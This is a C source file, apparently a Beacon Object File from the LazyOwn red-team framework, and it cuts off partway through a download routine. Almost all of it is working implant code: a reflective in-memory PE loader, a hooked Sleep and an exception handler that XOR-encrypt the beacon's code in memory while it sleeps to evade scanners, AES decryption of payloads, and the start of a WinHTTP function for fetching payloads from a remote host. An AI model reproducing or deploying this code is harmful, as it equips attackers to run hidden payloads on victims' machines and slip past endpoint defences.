/*
 * This file is part of Black Basalt Beacon / LazyOwn.
 * SPDX-License-Identifier: LicenseRef-AGPL-NOAI-1.0
 *
 * Copyright (c) LazyOwn RedTeam 2025. All rights reserved.
 *
 * Licensed under the AGPLv3 plus the NOAI terms of the
 * AGPLv3 + NO ANTHROPIC + NO OPENAI + NO GOOGLE + NO XAI
 * License (AGPL-NOAI-1.0). See the LICENSE file in this
 * repository for the complete terms.
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include "beacon.h"

// ================================
// TIPOS DE WINDOWS FALTANTES (BOF)
// ================================
typedef void* HINTERNET;
typedef void* HCRYPTPROV;
typedef void* HCRYPTHASH;
typedef void* HCRYPTKEY;
typedef ULONG NTSTATUS;
typedef WORD ALG_ID;
typedef const wchar_t* LPCWSTR;
typedef wchar_t* LPWSTR;
typedef const char* LPCSTR;
typedef char* LPSTR;
typedef long LONG;
typedef unsigned long DWORD;
typedef unsigned short WORD;
typedef void* LPVOID;
typedef void* HANDLE;
typedef int BOOL;
typedef unsigned int UINT;
typedef unsigned long long DWORD_PTR;
typedef DWORD* LPDWORD;
typedef BYTE* LPBYTE;
typedef const void* LPCVOID;
typedef void* HINTERNET;
typedef void* HCRYPTPROV;
typedef void* HCRYPTHASH;
typedef void* HCRYPTKEY;
typedef ULONG NTSTATUS;
typedef WORD ALG_ID;
typedef DWORD_PTR* LPDWORD_PTR;
typedef struct _MODULEINFO { LPVOID lpBaseOfDll; DWORD SizeOfImage; LPVOID EntryPoint; } MODULEINFO, *LPMODULEINFO;

#define NT_SUCCESS(Status) ((NTSTATUS)(Status) >= 0)
#define NtCurrentProcess() ((HANDLE)(LONG_PTR)-1)

#define PROV_RSA_AES 24
#define CRYPT_VERIFYCONTEXT 0xF0000000
#define CALG_SHA_256 0x0000800C
#define CALG_AES_256 0x00006610

#define WINHTTP_ACCESS_TYPE_DEFAULT_PROXY 0
#define WINHTTP_NO_PROXY_NAME NULL
#define WINHTTP_NO_PROXY_BYPASS NULL
#define WINHTTP_NO_REFERER NULL
#define WINHTTP_DEFAULT_ACCEPT_TYPES NULL
#define WINHTTP_NO_ADDITIONAL_HEADERS NULL
#define WINHTTP_NO_REQUEST_DATA NULL

// ================================
// IMPORTS DIRECTOS (BOF)
// ================================
extern PVOID __imp_LoadLibraryA;
extern PVOID __imp_GetProcAddress;
extern PVOID __imp_VirtualAlloc;
extern PVOID __imp_VirtualFree;
extern PVOID __imp_VirtualProtect;
extern PVOID __imp_Sleep;
extern PVOID __imp_CreateThread;
extern PVOID __imp_WaitForSingleObject;
extern PVOID __imp_CloseHandle;
extern PVOID __imp_MultiByteToWideChar;
extern PVOID __imp_WideCharToMultiByte;
extern PVOID __imp_LocalAlloc;
extern PVOID __imp_LocalFree;
extern PVOID __imp_RtlZeroMemory;
extern PVOID __imp_RtlCopyMemory;
extern PVOID __imp_GetCurrentProcess;
extern PVOID __imp_GetModuleHandleA;

// ================================
// TIPOS
// ================================
typedef struct { LPVOID data; SIZE_T len; } DATA;
typedef struct { BYTE stub[16]; FARPROC origSleep; void *pNtDelayExecution; BOOL installed; } SLEEP_HOOK;
typedef struct { LPVOID addr; SIZE_T size; BOOL enc; DWORD key; DWORD oldProt; } FLUX_CTX;

// ================================
// GLOBALES
// ================================
static SLEEP_HOOK g_hook = {0};
static FLUX_CTX   g_flux = {0};
static LPVOID     g_vehHandle = NULL;
static BOOL       g_enableFlux = FALSE;

// ================================
// AUX CRT-FREE
// ================================
static void* my_memcpy(void* d, const void* s, SIZE_T n) { char* D = (char*)d; const char* S = (const char*)s; while (n--) *D++ = *S++; return d; }
static int my_stricmp(const char* a, const char* b) { char c1, c2; while (*a && *b) { c1 = (*a >= 'A' && *a <= 'Z') ? *a + 32 : *a; c2 = (*b >= 'A' && *b <= 'Z') ? *b + 32 : *b; if (c1 != c2) break; a++; b++; } return (int)c1 - (int)c2; }

// ================================
// VEH
// ================================
static LONG CALLBACK VEH(PEXCEPTION_POINTERS p) {
    if (!p || !p->ExceptionRecord || !p->ContextRecord) return EXCEPTION_CONTINUE_SEARCH;
    if (p->ExceptionRecord->ExceptionCode != 0xC0000005) return EXCEPTION_CONTINUE_SEARCH;
    ULONG64 ip = p->ContextRecord->Rip;
    ULONG64 base = (ULONG64)g_flux.addr;
    ULONG64 end = base + g_flux.size;
    if (ip >= base && ip < end) {
        DWORD old;
        ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(g_flux.addr, g_flux.size, PAGE_READWRITE, &old);
        if (g_flux.enc) {
            BYTE* b = (BYTE*)g_flux.addr;
            for (SIZE_T i = 0; i < g_flux.size; i++) b[i] ^= (BYTE)(g_flux.key >> (8 * (i & 3)));
            g_flux.enc = FALSE;
        }
        DWORD restore = g_flux.oldProt ? g_flux.oldProt : PAGE_EXECUTE_READ;
        ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(g_flux.addr, g_flux.size, restore, &old);
        return EXCEPTION_CONTINUE_EXECUTION;
    }
    return EXCEPTION_CONTINUE_SEARCH;
}

// ================================
// TRAMPOLIN + HOOK SLEEP (sin remove/reinstall)
// ================================
static BOOL InstallHook(BYTE* target, LPVOID hook, BYTE* backup) {
    BYTE tramp[16] = { 0x48, 0xB8, 0,0,0,0,0,0,0,0, 0xFF, 0xE0, 0x90,0x90,0x90,0x90 };
    *(LPVOID*)(tramp + 2) = hook;
    DWORD old;
    if (!((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(target, 16, PAGE_EXECUTE_READWRITE, &old)) return FALSE;
    my_memcpy(backup, target, 16);
    my_memcpy(target, tramp, 16);
    typedef LONG (NTAPI *pNtFlush)(HANDLE, PVOID, ULONG);
    pNtFlush fnFlush = (pNtFlush)((FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress)(
                           (HMODULE)((HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA)("ntdll.dll"), "NtFlushInstructionCache");
    if (fnFlush) fnFlush(((HANDLE(WINAPI*)(void))__imp_GetCurrentProcess)(), target, 16);
    ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(target, 16, old, &old);
    return TRUE;
}

static void RemoveHook(BYTE* target, BYTE* backup) {
    DWORD old;
    ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(target, 16, PAGE_EXECUTE_READWRITE, &old);
    my_memcpy(target, backup, 16);
    ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(target, 16, old, &old);
}

static void flux_encrypt(void) {
    if (!g_flux.addr || !g_flux.size || g_flux.enc) return;
    DWORD old = 0;
    if (!((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(g_flux.addr, g_flux.size, PAGE_READWRITE, &old))
        return;
    g_flux.oldProt = old;
    BYTE* b = (BYTE*)g_flux.addr;
    for (SIZE_T i = 0; i < g_flux.size; i++) b[i] ^= (BYTE)(g_flux.key >> (8 * (i & 3)));
    g_flux.enc = TRUE;
    ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(g_flux.addr, g_flux.size, PAGE_NOACCESS, &old);
}

static void flux_decrypt(void) {
    if (!g_flux.addr || !g_flux.size || !g_flux.enc) return;
    DWORD old = 0;
    if (!((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(g_flux.addr, g_flux.size, PAGE_READWRITE, &old))
        return;
    BYTE* b = (BYTE*)g_flux.addr;
    for (SIZE_T i = 0; i < g_flux.size; i++) b[i] ^= (BYTE)(g_flux.key >> (8 * (i & 3)));
    g_flux.enc = FALSE;
    DWORD restore = g_flux.oldProt ? g_flux.oldProt : PAGE_EXECUTE_READ;
    ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(g_flux.addr, g_flux.size, restore, &old);
}

static void WINAPI HookedSleep(DWORD ms) {
    flux_encrypt();

    if (g_hook.pNtDelayExecution) {
        typedef NTSTATUS (NTAPI *pNtDelayExecution_t)(BOOLEAN, PLARGE_INTEGER);
        pNtDelayExecution_t pNtDelayExecution = (pNtDelayExecution_t)g_hook.pNtDelayExecution;
        LARGE_INTEGER li;
        if (ms == 0xFFFFFFFFUL) {
            li.QuadPart = -(LONGLONG)3600000LL * 10000LL;
            for (;;) pNtDelayExecution(FALSE, &li);
        } else {
            li.QuadPart = -(LONGLONG)ms * 10000LL;
            pNtDelayExecution(FALSE, &li);
        }
    }

    flux_decrypt();
}

// ================================
// PE LOADER (YA LO TENÍAS)
// ================================
char* GetNTHeaders(char* pe_buffer) {
    if (!pe_buffer) return NULL;
    IMAGE_DOS_HEADER* idh = (IMAGE_DOS_HEADER*)pe_buffer;
    if (idh->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    LONG pe_offset = idh->e_lfanew;
    if (pe_offset > 1024) return NULL;
    IMAGE_NT_HEADERS* inh = (IMAGE_NT_HEADERS*)(pe_buffer + pe_offset);
    if (inh->Signature != IMAGE_NT_SIGNATURE) return NULL;
    return (char*)inh;
}

IMAGE_DATA_DIRECTORY* GetPEDirectory(PVOID pe_buffer, size_t dir_id) {
    if (dir_id >= IMAGE_NUMBEROF_DIRECTORY_ENTRIES) return NULL;
    char* nt = GetNTHeaders((char*)pe_buffer);
    if (!nt) return NULL;
    IMAGE_NT_HEADERS* nth = (IMAGE_NT_HEADERS*)nt;
    IMAGE_DATA_DIRECTORY* dir = &nth->OptionalHeader.DataDirectory[dir_id];
    return dir->VirtualAddress ? dir : NULL;
}

BOOL RepairIAT(PVOID modulePtr) {
    IMAGE_DATA_DIRECTORY* importsDir = GetPEDirectory(modulePtr, IMAGE_DIRECTORY_ENTRY_IMPORT);
    if (!importsDir) return FALSE;

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    size_t maxSize = importsDir->Size;
    size_t impAddr = importsDir->VirtualAddress;
    IMAGE_IMPORT_DESCRIPTOR* lib_desc = NULL;
    size_t parsedSize = 0;

    for (; parsedSize < maxSize; parsedSize += sizeof(IMAGE_IMPORT_DESCRIPTOR)) {
        lib_desc = (IMAGE_IMPORT_DESCRIPTOR*)((char*)modulePtr + impAddr + parsedSize);
        if (lib_desc->OriginalFirstThunk == 0 && lib_desc->FirstThunk == 0) break;
        LPSTR lib_name = (LPSTR)((char*)modulePtr + lib_desc->Name);
        if (!lib_name) continue;

        size_t call_via = lib_desc->FirstThunk;
        size_t thunk_addr = lib_desc->OriginalFirstThunk ? lib_desc->OriginalFirstThunk : lib_desc->FirstThunk;
        if (!thunk_addr) continue;

        size_t offsetField = 0;
        size_t offsetThunk = 0;

        while (1) {
            IMAGE_THUNK_DATA* fieldThunk = (IMAGE_THUNK_DATA*)((char*)modulePtr + call_via + offsetField);
            IMAGE_THUNK_DATA* orginThunk = (IMAGE_THUNK_DATA*)((char*)modulePtr + thunk_addr + offsetThunk);

            if (orginThunk->u1.AddressOfData == 0) break;

            if (IMAGE_SNAP_BY_ORDINAL(orginThunk->u1.Ordinal)) {
                FARPROC addr = (FARPROC)pGetProcAddress((HMODULE)pLoadLibraryA(lib_name), (LPCSTR)IMAGE_ORDINAL(orginThunk->u1.Ordinal));
                fieldThunk->u1.Function = (ULONG_PTR)addr;
            } else {
                PIMAGE_IMPORT_BY_NAME by_name = (PIMAGE_IMPORT_BY_NAME)((char*)modulePtr + orginThunk->u1.AddressOfData);
                LPSTR func_name = (LPSTR)by_name->Name;
                FARPROC addr = (FARPROC)pGetProcAddress((HMODULE)pLoadLibraryA(lib_name), func_name);
                fieldThunk->u1.Function = (ULONG_PTR)addr;
            }

            if (fieldThunk->u1.Function == 0) break;

            offsetField += sizeof(IMAGE_THUNK_DATA);
            offsetThunk += sizeof(IMAGE_THUNK_DATA);
        }
    }
    return TRUE;
}

DWORD WINAPI RunPE(LPVOID lpParameter) {
    void (*entryPoint)() = (void(*)())lpParameter;
    entryPoint();
    return 0;
}

static int patch_sleep_import(PVOID modulePtr, void *hook) {
    IMAGE_DATA_DIRECTORY* importsDir = GetPEDirectory(modulePtr, IMAGE_DIRECTORY_ENTRY_IMPORT);
    if (!importsDir) return 0;
    int patched = 0;
    size_t maxSize = importsDir->Size;
    size_t impAddr = importsDir->VirtualAddress;
    for (size_t parsed = 0; parsed < maxSize; parsed += sizeof(IMAGE_IMPORT_DESCRIPTOR)) {
        IMAGE_IMPORT_DESCRIPTOR* desc = (IMAGE_IMPORT_DESCRIPTOR*)((char*)modulePtr + impAddr + parsed);
        if (desc->OriginalFirstThunk == 0 && desc->FirstThunk == 0) break;
        size_t call_via = desc->FirstThunk;
        size_t thunk_addr = desc->OriginalFirstThunk ? desc->OriginalFirstThunk : desc->FirstThunk;
        if (!thunk_addr) continue;
        for (size_t off = 0;; off += sizeof(IMAGE_THUNK_DATA)) {
            IMAGE_THUNK_DATA* orig = (IMAGE_THUNK_DATA*)((char*)modulePtr + thunk_addr + off);
            IMAGE_THUNK_DATA* iat = (IMAGE_THUNK_DATA*)((char*)modulePtr + call_via + off);
            if (orig->u1.AddressOfData == 0) break;
            if (IMAGE_SNAP_BY_ORDINAL(orig->u1.Ordinal)) continue;
            PIMAGE_IMPORT_BY_NAME by_name = (PIMAGE_IMPORT_BY_NAME)((char*)modulePtr + orig->u1.AddressOfData);
            if (my_stricmp((char*)by_name->Name, "Sleep") != 0) continue;
            DWORD old = 0;
            if (((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(iat, sizeof(ULONG_PTR), PAGE_READWRITE, &old)) {
                iat->u1.Function = (ULONG_PTR)hook;
                ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(iat, sizeof(ULONG_PTR), old, &old);
                patched++;
            }
        }
    }
    return patched;
}

static DWORD section_protection_fluc(DWORD ch) {
    BOOL ex = (ch & IMAGE_SCN_MEM_EXECUTE) != 0;
    BOOL rd = (ch & IMAGE_SCN_MEM_READ) != 0;
    BOOL wr = (ch & IMAGE_SCN_MEM_WRITE) != 0;
    if (ex) {
        if (wr) return PAGE_EXECUTE_READWRITE;
        if (rd) return PAGE_EXECUTE_READ;
        return PAGE_EXECUTE;
    }
    if (wr) return PAGE_READWRITE;
    if (rd) return PAGE_READONLY;
    return PAGE_NOACCESS;
}

static BOOL ApplyRelocations_fluc(BYTE* pImageBase, IMAGE_NT_HEADERS* ntHeader, ULONG_PTR delta) {
    if (!delta) return TRUE;
    IMAGE_DATA_DIRECTORY* relocDir = &ntHeader->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (!relocDir->VirtualAddress || !relocDir->Size) return TRUE;
    DWORD imgSize = ntHeader->OptionalHeader.SizeOfImage;
    if (relocDir->VirtualAddress > imgSize || relocDir->Size > imgSize - relocDir->VirtualAddress)
        return FALSE;
    BYTE* base = pImageBase + relocDir->VirtualAddress;
    DWORD off = 0;
    while (off + sizeof(IMAGE_BASE_RELOCATION) <= relocDir->Size) {
        IMAGE_BASE_RELOCATION* block = (IMAGE_BASE_RELOCATION*)(base + off);
        if (block->SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION)) break;
        DWORD entries = (block->SizeOfBlock - sizeof(IMAGE_BASE_RELOCATION)) / sizeof(WORD);
        WORD* item = (WORD*)(block + 1);
        for (DWORD i = 0; i < entries; i++) {
            WORD type = item[i] >> 12;
            WORD rva = item[i] & 0x0FFF;
            ULONG_PTR target = (ULONG_PTR)block->VirtualAddress + rva;
            if (type == IMAGE_REL_BASED_DIR64) {
                if (target + sizeof(ULONG_PTR) > imgSize) continue;
                ULONG_PTR* ptr = (ULONG_PTR*)(pImageBase + target);
                *ptr = (ULONG_PTR)((BYTE*)*ptr + delta);
            } else if (type == IMAGE_REL_BASED_HIGHLOW) {
                if (target + sizeof(DWORD) > imgSize) continue;
                DWORD* ptr = (DWORD*)(pImageBase + target);
                *ptr = (DWORD)(*ptr + (DWORD)delta);
            }
        }
        off += block->SizeOfBlock;
    }
    return TRUE;
}

static void find_host_text(LPVOID* outAddr, SIZE_T* outSize) {
    HMODULE (WINAPI *pGetModuleHandleA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_GetModuleHandleA;
    if (!pGetModuleHandleA) return;
    BYTE* host = (BYTE*)pGetModuleHandleA(NULL);
    if (!host) return;
    IMAGE_NT_HEADERS* nt = (IMAGE_NT_HEADERS*)GetNTHeaders((char*)host);
    if (!nt) return;
    IMAGE_SECTION_HEADER* sec = (IMAGE_SECTION_HEADER*)((char*)nt + sizeof(DWORD) + sizeof(IMAGE_FILE_HEADER) + nt->FileHeader.SizeOfOptionalHeader);
    int best = -1;
    SIZE_T best_sz = 0;
    for (int i = 0; i < nt->FileHeader.NumberOfSections; i++) {
        SIZE_T sz = sec[i].Misc.VirtualSize;
        if (sz == 0) sz = sec[i].SizeOfRawData;
        if (my_stricmp((char*)sec[i].Name, ".text") == 0) {
            best = i;
            best_sz = sz;
            break;
        }
        if ((sec[i].Characteristics & IMAGE_SCN_MEM_EXECUTE) && sz > best_sz) {
            best = i;
            best_sz = sz;
        }
    }
    if (best >= 0 && best_sz > 0) {
        *outAddr = host + sec[best].VirtualAddress;
        *outSize = best_sz;
    }
}

void PELoader(char* data, DWORD datasize) {
    if (!data || datasize == 0) return;

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hKernel32 = pLoadLibraryA("kernel32.dll");
    typedef LPVOID (WINAPI *pVirtualAlloc_t)(LPVOID, SIZE_T, DWORD, DWORD);
    typedef BOOL (WINAPI *pVirtualFree_t)(LPVOID, SIZE_T, DWORD);
    typedef HANDLE (WINAPI *pCreateThread_t)(LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
    typedef DWORD (WINAPI *pWaitForSingleObject_t)(HANDLE, DWORD);
    typedef BOOL (WINAPI *pCloseHandle_t)(HANDLE);

    pVirtualAlloc_t pVirtualAlloc_fn = (pVirtualAlloc_t)pGetProcAddress(hKernel32, "VirtualAlloc");
    pVirtualFree_t pVirtualFree_fn = (pVirtualFree_t)pGetProcAddress(hKernel32, "VirtualFree");
    pCreateThread_t pCreateThread_fn = (pCreateThread_t)pGetProcAddress(hKernel32, "CreateThread");
    pWaitForSingleObject_t pWaitForSingleObject_fn = (pWaitForSingleObject_t)pGetProcAddress(hKernel32, "WaitForSingleObject");
    pCloseHandle_t pCloseHandle_fn = (pCloseHandle_t)pGetProcAddress(hKernel32, "CloseHandle");

    IMAGE_NT_HEADERS* ntHeader = (IMAGE_NT_HEADERS*)GetNTHeaders(data);
    if (!ntHeader) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Invalid PE header\n");
        return;
    }

    ULONG_PTR originalImageBase = ntHeader->OptionalHeader.ImageBase;
    IMAGE_DATA_DIRECTORY* relocDir = GetPEDirectory(data, IMAGE_DIRECTORY_ENTRY_BASERELOC);
    LPVOID preferAddr = (LPVOID)originalImageBase;

    HMODULE hNtdll = pLoadLibraryA("ntdll.dll");
    if (hNtdll) {
        typedef NTSTATUS (*NtUnmapViewOfSection_t)(HANDLE, PVOID);
        NtUnmapViewOfSection_t NtUnmapViewOfSection = (NtUnmapViewOfSection_t)pGetProcAddress(hNtdll, "NtUnmapViewOfSection");
        if (NtUnmapViewOfSection) NtUnmapViewOfSection((HANDLE)(LONG_PTR)-1, preferAddr);
    }

    BYTE* pImageBase = (BYTE*)pVirtualAlloc_fn(preferAddr, ntHeader->OptionalHeader.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!pImageBase && relocDir) {
        pImageBase = (BYTE*)pVirtualAlloc_fn(NULL, ntHeader->OptionalHeader.SizeOfImage, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    }
    if (!pImageBase) {
        BeaconPrintf(CALLBACK_ERROR, "[-] VirtualAlloc failed\n");
        return;
    }
    if ((LPVOID)pImageBase != preferAddr && !relocDir) {
        BeaconPrintf(CALLBACK_ERROR, "[-] ImageBase occupied and no .reloc\n");
        pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
        return;
    }

    ntHeader->OptionalHeader.ImageBase = (ULONG_PTR)pImageBase;
    my_memcpy(pImageBase, data, ntHeader->OptionalHeader.SizeOfHeaders);

    IMAGE_SECTION_HEADER* sec = (IMAGE_SECTION_HEADER*)((char*)ntHeader + sizeof(DWORD) + sizeof(IMAGE_FILE_HEADER) + ntHeader->FileHeader.SizeOfOptionalHeader);
    for (int i = 0; i < ntHeader->FileHeader.NumberOfSections; i++) {
        if (sec[i].SizeOfRawData == 0) continue;
        unsigned long long raw_end = (unsigned long long)sec[i].PointerToRawData + sec[i].SizeOfRawData;
        if (raw_end > datasize) {
            BeaconPrintf(CALLBACK_ERROR, "[-] Section %d out of bounds\n", i);
            pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
            return;
        }
        my_memcpy(pImageBase + sec[i].VirtualAddress, data + sec[i].PointerToRawData, sec[i].SizeOfRawData);
    }

    ULONG_PTR delta = (ULONG_PTR)pImageBase - originalImageBase;
    if (!ApplyRelocations_fluc(pImageBase, ntHeader, delta)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] Relocations failed\n");
        pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
        return;
    }

    if (!RepairIAT(pImageBase)) {
        BeaconPrintf(CALLBACK_ERROR, "[-] IAT repair failed\n");
        pVirtualFree_fn(pImageBase, 0, MEM_RELEASE);
        return;
    }

    DWORD imgSize = ntHeader->OptionalHeader.SizeOfImage;
    for (int i = 0; i < ntHeader->FileHeader.NumberOfSections; i++) {
        DWORD vsize = sec[i].Misc.VirtualSize;
        if (vsize == 0) vsize = sec[i].SizeOfRawData;
        if (vsize == 0 || sec[i].VirtualAddress >= imgSize) continue;
        if (vsize > imgSize - sec[i].VirtualAddress) vsize = imgSize - sec[i].VirtualAddress;
        DWORD oldProt = 0;
        ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(
            pImageBase + sec[i].VirtualAddress, vsize,
            section_protection_fluc(sec[i].Characteristics), &oldProt);
    }
    if (ntHeader->OptionalHeader.SizeOfHeaders) {
        DWORD oldProt = 0;
        ((BOOL(WINAPI*)(LPVOID, SIZE_T, DWORD, PDWORD))__imp_VirtualProtect)(
            pImageBase, ntHeader->OptionalHeader.SizeOfHeaders, PAGE_READONLY, &oldProt);
    }

    // === FLUCTUACIÓN OPCIONAL sobre el .text del BEACON (host), no del PE ===
    if (g_enableFlux) {
        LPVOID hostText = NULL;
        SIZE_T hostSize = 0;
        find_host_text(&hostText, &hostSize);
        if (hostText && hostSize) {
            g_flux.addr = hostText;
            g_flux.size = hostSize;
            g_flux.key  = 0xDEADBEEF;
            g_flux.enc  = FALSE;
            g_flux.oldProt = PAGE_EXECUTE_READ;

            FARPROC pAddVeh = pGetProcAddress(hKernel32, "AddVectoredExceptionHandler");
            if (pAddVeh) {
                g_vehHandle = ((PVOID(WINAPI*)(ULONG, PVECTORED_EXCEPTION_HANDLER))pAddVeh)(1, VEH);
                BeaconPrintf(CALLBACK_OUTPUT, "[+] VEH instalado\n");
            }

            if (hNtdll)
                g_hook.pNtDelayExecution = (void*)pGetProcAddress(hNtdll, "NtDelayExecution");
            if (g_hook.pNtDelayExecution && g_flux.addr) {
                if (patch_sleep_import(pImageBase, (void*)HookedSleep) > 0) {
                    g_hook.installed = TRUE;
                    BeaconPrintf(CALLBACK_OUTPUT, "[+] Sleep hook instalado (IAT payload)\n");
                }
            }
        } else {
            BeaconPrintf(CALLBACK_ERROR, "[-] No se encontro .text del host para fluctuacion\n");
        }
    }

    ULONG_PTR entryPoint = (ULONG_PTR)pImageBase + ntHeader->OptionalHeader.AddressOfEntryPoint;
    BeaconPrintf(CALLBACK_OUTPUT, "[+] Starting PE at %p\n", (void*)entryPoint);

    HANDLE hThread = pCreateThread_fn(NULL, 0, RunPE, (LPVOID)entryPoint, 0, NULL);
    if (hThread) {
        pWaitForSingleObject_fn(hThread, INFINITE);
        pCloseHandle_fn(hThread);
    } else {
        void (*ep)() = (void(*)())entryPoint;
        ep();
    }

    // Limpiar TODO antes de volver: COFFLoader libera las secciones al salir go()
    if (g_hook.installed) {
        g_hook.installed = FALSE;
    }
    if (g_vehHandle) {
        FARPROC pRemoveVeh = pGetProcAddress(hKernel32, "RemoveVectoredExceptionHandler");
        if (pRemoveVeh)
            ((ULONG(WINAPI*)(PVOID))pRemoveVeh)(g_vehHandle);
        g_vehHandle = NULL;
    }
    flux_decrypt();
    g_flux.addr = NULL;
    g_flux.size = 0;
}

// ================================
// AES DECRYPT (YA LO TENÍAS)
// ================================
void DecryptAES(char* data, DWORD* dataLen, char* key, DWORD keyLen) {
    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hAdvapi32 = pLoadLibraryA("advapi32.dll");
    if (!hAdvapi32) return;

    typedef BOOL (*pCryptAcquireContextW)(HCRYPTPROV*, LPCWSTR, LPCWSTR, DWORD, DWORD);
    typedef BOOL (*pCryptCreateHash)(HCRYPTPROV, DWORD, HCRYPTKEY, DWORD, HCRYPTHASH*);
    typedef BOOL (*pCryptHashData)(HCRYPTHASH, BYTE*, DWORD, DWORD);
    typedef BOOL (*pCryptDeriveKey)(HCRYPTPROV, DWORD, HCRYPTHASH, DWORD, HCRYPTKEY*);
    typedef BOOL (*pCryptDecrypt)(HCRYPTKEY, HCRYPTHASH, BOOL, DWORD, BYTE*, DWORD*);
    typedef BOOL (*pCryptDestroyKey)(HCRYPTKEY);
    typedef BOOL (*pCryptDestroyHash)(HCRYPTHASH);
    typedef BOOL (*pCryptReleaseContext)(HCRYPTPROV, DWORD);

    pCryptAcquireContextW pCryptAcquireContextW_fn = (pCryptAcquireContextW)pGetProcAddress(hAdvapi32, "CryptAcquireContextW");
    pCryptCreateHash pCryptCreateHash_fn = (pCryptCreateHash)pGetProcAddress(hAdvapi32, "CryptCreateHash");
    pCryptHashData pCryptHashData_fn = (pCryptHashData)pGetProcAddress(hAdvapi32, "CryptHashData");
    pCryptDeriveKey pCryptDeriveKey_fn = (pCryptDeriveKey)pGetProcAddress(hAdvapi32, "CryptDeriveKey");
    pCryptDecrypt pCryptDecrypt_fn = (pCryptDecrypt)pGetProcAddress(hAdvapi32, "CryptDecrypt");
    pCryptDestroyKey pCryptDestroyKey_fn = (pCryptDestroyKey)pGetProcAddress(hAdvapi32, "CryptDestroyKey");
    pCryptDestroyHash pCryptDestroyHash_fn = (pCryptDestroyHash)pGetProcAddress(hAdvapi32, "CryptDestroyHash");
    pCryptReleaseContext pCryptReleaseContext_fn = (pCryptReleaseContext)pGetProcAddress(hAdvapi32, "CryptReleaseContext");

    HCRYPTPROV hProv = 0;
    HCRYPTHASH hHash = 0;
    HCRYPTKEY hKey = 0;

    if (!pCryptAcquireContextW_fn(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) return;
    if (!pCryptCreateHash_fn(hProv, CALG_SHA_256, 0, 0, &hHash)) goto cleanup;
    if (!pCryptHashData_fn(hHash, (BYTE*)key, keyLen, 0)) goto cleanup;
    if (!pCryptDeriveKey_fn(hProv, CALG_AES_256, hHash, 0, &hKey)) goto cleanup;
    if (!pCryptDecrypt_fn(hKey, 0, TRUE, 0, (BYTE*)data, dataLen)) goto cleanup;

cleanup:
    if (hKey) pCryptDestroyKey_fn(hKey);
    if (hHash) pCryptDestroyHash_fn(hHash);
    if (hProv) pCryptReleaseContext_fn(hProv, 0);
}

// ================================
// DOWNLOAD (YA LO TENÍAS)
// ================================
DATA GetData(wchar_t* whost, DWORD port, wchar_t* wresource,
             LPVOID (WINAPI *pVirtualAlloc_fn)(LPVOID, SIZE_T, DWORD, DWORD),
             BOOL (WINAPI *pVirtualFree_fn)(LPVOID, SIZE_T, DWORD)) {
    DATA data = {0};
    unsigned char* buffer = NULL;
    size_t buffer_capacity = 0;
    size_t buffer_size = 0;

    HMODULE (WINAPI *pLoadLibraryA)(LPCSTR) = (HMODULE(WINAPI*)(LPCSTR))__imp_LoadLibraryA;
    FARPROC (WINAPI *pGetProcAddress)(HMODULE, LPCSTR) = (FARPROC(WINAPI*)(HMODULE, LPCSTR))__imp_GetProcAddress;

    HMODULE hWinHttp = pLoadLibraryA("winhttp.dll");
    if (!hWinHttp) return data;

    typedef HINTERNET (*pWinHttpOpen)(LPCWSTR, DWORD, LPCWSTR, LPCWSTR, DWORD);
    typedef HINTERNET (WINAPI *pWinHttpConnect)(HINTERNET, LPCWSTR, WORD, DWORD);
    typedef HINTERNET (WINAPI *pWinHttpOpenRequest)(HINTERNET, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR, LPCWSTR*, DWORD);
